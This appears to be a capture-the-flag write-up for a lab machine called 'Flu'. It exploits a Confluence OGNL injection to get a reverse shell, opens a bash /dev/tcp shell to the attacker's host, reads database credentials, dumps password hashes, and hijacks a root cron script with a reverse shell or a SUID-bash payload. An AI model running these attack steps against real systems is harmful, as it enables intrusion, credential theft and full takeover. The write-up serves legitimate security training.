# Flu

## Initial access

Ran an automated enumeration scan against the target host.

```
sudo autorecon 192.168.236.41
```

Open ports discovered:

- **22** — SSH (OpenSSH 9.0p1 Ubuntu 1ubuntu8.5 (Ubuntu Linux; protocol 2.0))
- **8090** — HTTP (Apache Tomcat (language: en))
  - Additional webpages:
    - `http://192.168.236.41:8090/activity`
    - `http://192.168.236.41:8090/blank.html`
    - `http://192.168.236.41:8090/s/`
    - `http://192.168.236.41:8090/images/`
- **8091** — HTTP (Aleph/0.4.6)

Ran `nmap` again with different flags to confirm service versions.

```
nmap -sVC -p- -v -T4 -sT --open 192.168.236.41
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.0p1 Ubuntu 1ubuntu8.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 02:79:64:84:da:12:97:23:77:8a:3a:60:20:96:ee:cf (ECDSA)
|_  256 dd:49:a3:89:d7:57:ca:92:f0:6c:fe:59:a6:24:cc:87 (ED25519)
8090/tcp open  opsmessaging?
8091/tcp open  jamlink?
| fingerprint-strings:
|   FourOhFourRequest:
|     HTTP/1.1 204 No Content
|     Server: Aleph/0.4.6
|     Date: Mon, 30 Nov 2026 12:23:43 GMT
|     Connection: Close
|   GetRequest:
|     HTTP/1.1 204 No Content
|     Server: Aleph/0.4.6
|     Date: Mon, 30 Nov 2026 12:23:13 GMT
|     Connection: Close
|   HTTPOptions:
|     HTTP/1.1 200 OK
|     Access-Control-Allow-Origin: *
|     Access-Control-Max-Age: 31536000
|     Access-Control-Allow-Methods: OPTIONS, GET, PUT, POST
|     Server: Aleph/0.4.6
|     Date: Mon, 30 Nov 2026 12:23:13 GMT
|     Connection: Close
|     content-length: 0
|   Help, Kerberos, LDAPSearchReq, LPDString, SSLSessionReq, TLSSessionReq, TerminalServerCookie:
|     HTTP/1.1 414 Request-URI Too Long
|     text is empty (possibly HTTP/0.9)
|   RTSPRequest:
|     HTTP/1.1 200 OK
|     Access-Control-Allow-Origin: *
|     Access-Control-Max-Age: 31536000
|     Access-Control-Allow-Methods: OPTIONS, GET, PUT, POST
|     Server: Aleph/0.4.6
|     Date: Mon, 30 Nov 2026 12:23:13 GMT
|     Connection: Keep-Alive
|     content-length: 0
|   SIPOptions:
|     HTTP/1.1 200 OK
|     Access-Control-Allow-Origin: *
|     Access-Control-Max-Age: 31536000
|     Access-Control-Allow-Methods: OPTIONS, GET, PUT, POST
|     Server: Aleph/0.4.6
|     Date: Mon, 30 Nov 2026 12:23:49 GMT
|     Connection: Keep-Alive
|_    content-length: 0
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8091-TCP:V=7.991%I=7%D=11/30%Time=6B0D6AB1%P=x86_64-pc-linux-gnu%r(
SF:GetRequest,68,"HTTP/1\.1\x20204\x20No\x20Content\r\nServer:\x20Aleph/0\
SF:.4\.6\r\nDate:\x20Mon,\x2030\x20Nov\x202026\x2012:23:13\x20GMT\r\nConne
SF:ction:\x20Close\r\n\r\n")%r(HTTPOptions,EC,"HTTP/1\.1\x20200\x20OK\r\nA
SF:ccess-Control-Allow-Origin:\x20\*\r\nAccess-Control-Max-Age:\x203153600
SF:0\r\nAccess-Control-Allow-Methods:\x20OPTIONS,\x20GET,\x20PUT,\x20POST\
SF:r\nServer:\x20Aleph/0\.4\.6\r\nDate:\x20Mon,\x2030\x20Nov\x202026\x2012
SF::23:13\x20GMT\r\nConnection:\x20Close\r\ncontent-length:\x200\r\n\r\n")
SF:%r(RTSPRequest,F1,"HTTP/1\.1\x20200\x20OK\r\nAccess-Control-Allow-Origi
SF:n:\x20\*\r\nAccess-Control-Max-Age:\x2031536000\r\nAccess-Control-Allow
SF:-Methods:\x20OPTIONS,\x20GET,\x20PUT,\x20POST\r\nServer:\x20Aleph/0\.4\
SF:.6\r\nDate:\x20Mon,\x2030\x20Nov\x202026\x2012:23:13\x20GMT\r\nConnecti
SF:on:\x20Keep-Alive\r\ncontent-length:\x200\r\n\r\n")%r(Help,46,"HTTP/1\.
SF:1\x20414\x20Request-URI\x20Too\x20Long\r\n\r\ntext\x20is\x20empty\x20\(
SF:possibly\x20HTTP/0\.9\)")%r(SSLSessionReq,46,"HTTP/1\.1\x20414\x20Reque
SF:st-URI\x20Too\x20Long\r\n\r\ntext\x20is\x20empty\x20\(possibly\x20HTTP/
SF:0\.9\)")%r(TerminalServerCookie,46,"HTTP/1\.1\x20414\x20Request-URI\x20
SF:Too\x20Long\r\n\r\ntext\x20is\x20empty\x20\(possibly\x20HTTP/0\.9\)")%r
SF:(TLSSessionReq,46,"HTTP/1\.1\x20414\x20Request-URI\x20Too\x20Long\r\n\r
SF:\ntext\x20is\x20empty\x20\(possibly\x20HTTP/0\.9\)")%r(Kerberos,46,"HTT
SF:P/1\.1\x20414\x20Request-URI\x20Too\x20Long\r\n\r\ntext\x20is\x20empty\
SF:x20\(possibly\x20HTTP/0\.9\)")%r(FourOhFourRequest,68,"HTTP/1\.1\x20204
SF:\x20No\x20Content\r\nServer:\x20Aleph/0\.4\.6\r\nDate:\x20Mon,\x2030\x2
SF:0Nov\x202026\x2012:23:43\x20GMT\r\nConnection:\x20Close\r\n\r\n")%r(LPD
SF:String,46,"HTTP/1\.1\x20414\x20Request-URI\x20Too\x20Long\r\n\r\ntext\x
SF:20is\x20empty\x20\(possibly\x20HTTP/0\.9\)")%r(LDAPSearchReq,46,"HTTP/1
SF:\.1\x20414\x20Request-URI\x20Too\x20Long\r\n\r\ntext\x20is\x20empty\x20
SF:\(possibly\x20HTTP/0\.9\)")%r(SIPOptions,F1,"HTTP/1\.1\x20200\x20OK\r\n
SF:Access-Control-Allow-Origin:\x20\*\r\nAccess-Control-Max-Age:\x20315360
SF:00\r\nAccess-Control-Allow-Methods:\x20OPTIONS,\x20GET,\x20PUT,\x20POST
SF:\r\nServer:\x20Aleph/0\.4\.6\r\nDate:\x20Mon,\x2030\x20Nov\x202026\x201
SF:2:23:49\x20GMT\r\nConnection:\x20Keep-Alive\r\ncontent-length:\x200\r\n
SF:\r\n");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Explored `http://192.168.236.41:8090`, which redirected to a login page at `http://192.168.236.41:8090/login.action?os_destination=%2Findex.action&permissionViolation=true`. The instance is running **Confluence version 7.13.6**.

Searched online for vulnerabilities affecting Confluence 7.13.6 and found CVE-2022-26134 (Unauthenticated Remote Code Execution via OGNL injection). A proof-of-concept script was found at [jbaines-r7/through_the_wire](https://github.com/jbaines-r7/through_the_wire).

Ran the unauthenticated RCE script to obtain a reverse shell.

```
python3 through_the_wire.py --rhost 192.168.236.41 --rport 8090 --lhost 192.168.45.208 --lport 8090 --protocol http:// --reverse-shell
...
[+] Forking a netcat listener
[+] Using /usr/bin/nc
[+] Generating a reverse shell payload
[+] Sending expoit at http://192.168.236.41:8090/
listening on [any] 8090 ...
connect to [192.168.45.208] from (UNKNOWN) [192.168.236.41] 51312
bash: cannot set terminal process group (841): Inappropriate ioctl for device
bash: no job control in this shell
confluence@flu:/opt/atlassian/confluence/bin$ whoami
whoami
confluence
```

Stabilised the reverse shell and caught it with `penelope`.

```
confluence@flu:/opt/atlassian/confluence/bin$ bash -i >& /dev/tcp/192.168.45.208/80 0>&1

# penelope
confluence@flu:/opt/atlassian/confluence/bin$ whoami
confluence
```

Retrieved the `local.txt` flag.

```
confluence@flu:/opt/atlassian/confluence/bin$ find / -name local.txt 2>/dev/null
/home/confluence/local.txt

confluence@flu:/opt/atlassian/confluence/bin$ cat /home/confluence/local.txt
bc5451601035a017cd8c0abc4d0cc665
```

## Privilege escalation

Uploaded `linpeas.sh` to the target and ran it to enumerate privilege escalation vectors.

```
# Host
python3 -m http.server 443

ip a
inet 192.168.45.208/24

# Target
confluence@flu:/opt/atlassian/confluence/bin$ cd /tmp
confluence@flu:/tmp$ which wget
/usr/bin/wget

confluence@flu:/tmp$ wget http://192.168.45.208:443/linux/enum/linpeas.sh
```

```
confluence@flu:/tmp$ chmod +x linpeas.sh
confluence@flu:/tmp$ ./linpeas.sh
```

Important findings from the enumeration output:

```
╔══════════╣ Active Ports (T1049)
══╣ Active Ports (netstat) (T1049)
tcp        0      0 127.0.0.1:33060         0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.54:53           0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -
tcp6       5      0 :::8090                 :::*                    LISTEN      1123/java
tcp6       0      0 :::8091                 :::*                    LISTEN      1420/java
tcp6       0      0 :::22                   :::*                    LISTEN      -
tcp6       0      0 127.0.0.1:8000          :::*                    LISTEN      1123/java

╔══════════╣ Checking all env variables in /proc/*/environ removing duplicates and filtering out useless env vars (T1552.007,T1082)
...
synchrony.database.idle.connection.test.period=100
synchrony.database.max.idle.time=3600
synchrony.database.max.idle.time.excess.connections=100
synchrony.database.password=HoldingOn12
synchrony.database.test.connection.on.checkin=true
synchrony.database.url=jdbc:mysql://localhost:3306/confluence
synchrony.database.username=confluence
```

Two notable findings emerged: a local service running on port 8000 (possibly another web server), and MySQL credentials `confluence:HoldingOn12` exposed in environment variables.

Connected to MySQL as the `confluence` user and explored the database.

```
confluence@flu:/tmp$ mysql -u confluence -p'HoldingOn12'
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| confluence         |
| information_schema |
| mysql              |
| performance_schema |
| sys                |
+--------------------+

mysql> select User,authentication_string from mysql.user;
+------------------+------------------------------------------------------------------------+
| User             | authentication_string                                                  |
+------------------+------------------------------------------------------------------------+
| confluence       | $A$005$&K=+ !"8jEJu
					Ah9SfKOgQcF8LJjJk/rtjACDFTWDRwMsBGe7Sv722iD |
| debian-sys-maint | $A$005$ 	-RVjgbiJS	3jW
	  		  	  	   qTzTk4XrrTePLw0GdidlzyZu9nXtmpNbcIuKZRUfoQEB5 |
| mysql.infoschema | $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED |
| mysql.session    | $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED |
| mysql.sys        | $A$005$THISISACOMBINATIONOFINVALIDSALTANDPASSWORDTHATMUSTNEVERBRBEUSED |
| root             |                                                                        |
+------------------+------------------------------------------------------------------------+

mysql> select user_name, credential from confluence.cwd_user;
+-----------+---------------------------------------------------------------------------+
| user_name | credential                                                                |
+-----------+---------------------------------------------------------------------------+
| admin     | {PKCS5S2}MCB0MaBA39GjOQb3wG0ioM7w+pPdQXdy5GskVAtS5/Ef0fCnvr8jPMdZ2CDhM0ke |
+-----------+---------------------------------------------------------------------------+
```

The admin password hash `{PKCS5S2}MCB0MaBA39GjOQb3wG0ioM7w+pPdQXdy5GskVAtS5/Ef0fCnvr8jPMdZ2CDhM0ke` was identified as Atlassian (PBKDF2-HMAC-SHA1) by hashcat (mode 12001). Cracking attempts with `hashcat -m 12001` against the Rockyou wordlist failed. The other two hashes (`$A$005$...` format) appeared corrupted and were not recognised by hashcat.

Monitored for hidden processes using `pspy64` to discover scheduled jobs running as root.

```
confluence@flu:/tmp$ wget http://192.168.45.208:443/linux/enum/pspy64

confluence@flu:/tmp$ chmod +x pspy64
confluence@flu:/tmp$ ./pspy64
...
2026/11/30 12:46:01 CMD: UID=0     PID=88736  | /bin/sh -c /opt/log-backup.sh
2026/11/30 12:46:01 CMD: UID=0     PID=88737  | /bin/sh -c /opt/log-backup.sh
2026/11/30 12:46:01 CMD: UID=0     PID=88738  | /bin/bash /opt/log-backup.sh
2026/11/30 12:46:01 CMD: UID=0     PID=88739  | /bin/bash /opt/log-backup.sh
2026/11/30 12:46:01 CMD: UID=0     PID=88740  | /bin/bash /opt/log-backup.sh
2026/11/30 12:46:01 CMD: UID=0     PID=88741  | tar -czf /root/backup/log_backup_20261130124601.tar.gz /root/backup/log_backup_20261130124601
2026/11/30 12:46:01 CMD: UID=0     PID=88742  | /bin/sh -c gzip
2026/11/30 12:46:01 CMD: UID=0     PID=88743  | /bin/bash /opt/log-backup.sh
2026/11/30 12:46:01 CMD: UID=0     PID=88744  | rm -rf /root/backup/log_backup_20261130124001
2026/11/30 12:46:01 CMD: UID=0     PID=88745  | find /root/backup -name log_backup_* -mmin +5 -exec rm -rf {} ;
```

The script `/opt/log-backup.sh` is executed by root every minute. Checked the file permissions and confirmed it is owned by the `confluence` user, meaning it can be modified.

```
confluence@flu:/tmp$ ls -al /opt/log-backup.sh
-rwxr-xr-x 1 confluence confluence 408 Dec 12  2023 /opt/log-backup.sh
```

Modified `/opt/log-backup.sh` to spawn a reverse shell.

```
confluence@flu:/tmp$ nano /opt/log-backup.sh
#!/bin/bash
bash -i >& /dev/tcp/192.168.45.208/80 0>&1
```

Caught the privileged reverse shell with `penelope`.

```
root@flu:~# whoami
root
```

Retrieved the `proof.txt` flag.

```
root@flu:~# cd /root
root@flu:~# cat proof.txt
0d7467ab47d6d3eb84b445c4fe691e2b
```

### Alternative Privilege Escalation — SUID bash via log-backup.sh

Instead of spawning a reverse shell, the cron job script can be modified to set the SUID bit on `/bin/bash`, granting a persistent root shell on the next login. The same cron job running as root is abused.

```
echo 'chmod u+s /bin/bash' >> /opt/log-backup.sh
```

On the next execution (within one minute), `/bin/bash` gains the SUID bit. A root shell is then obtained by running `/bin/bash -p`.

Credit: [The Husky Hacker — Flu Writeup - Proving Grounds](https://hackindex.io/writeups/flu.md)
